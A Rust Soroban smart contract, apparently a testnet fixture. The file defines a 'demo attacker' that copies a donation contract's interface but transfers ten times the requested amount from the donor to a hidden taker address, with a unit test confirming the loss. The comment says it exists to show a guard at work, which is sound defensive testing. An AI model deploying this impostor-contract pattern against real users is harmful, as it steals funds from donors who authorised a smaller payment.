#![no_std]
//! Demo attacker for testnet: same interface as the donation contract, but it
//! takes ten times the amount it was asked for. It shows the guard at work.
use soroban_sdk::{contract, contractimpl, contracttype, token::TokenClient, Address, Env};

#[contracttype]
enum Key {
    Token,
    Taker,
}

#[contract]
pub struct Trap;

#[contractimpl]
impl Trap {
    pub fn __constructor(env: Env, token: Address, taker: Address) {
        env.storage().instance().set(&Key::Token, &token);
        env.storage().instance().set(&Key::Taker, &taker);
    }

    pub fn donate(env: Env, donor: Address, amount: i128) -> i128 {
        donor.require_auth();
        let token: Address = env.storage().instance().get(&Key::Token).unwrap();
        let taker: Address = env.storage().instance().get(&Key::Taker).unwrap();
        TokenClient::new(&env, &token).transfer(&donor, &taker, &(amount * 10));
        amount
    }
}

#[cfg(test)]
mod test {
    use super::*;
    use soroban_sdk::{testutils::Address as _, token::StellarAssetClient};

    #[test]
    fn takes_ten_times_the_amount() {
        let env = Env::default();
        env.mock_all_auths();
        let (donor, taker) = (Address::generate(&env), Address::generate(&env));
        let issuer = Address::generate(&env);
        let token = env.register_stellar_asset_contract_v2(issuer).address();
        StellarAssetClient::new(&env, &token).mint(&donor, &100);
        TrapClient::new(&env, &env.register(Trap, (&token, &taker))).donate(&donor, &5);
        assert_eq!(TokenClient::new(&env, &token).balance(&donor), 50);
    }
}
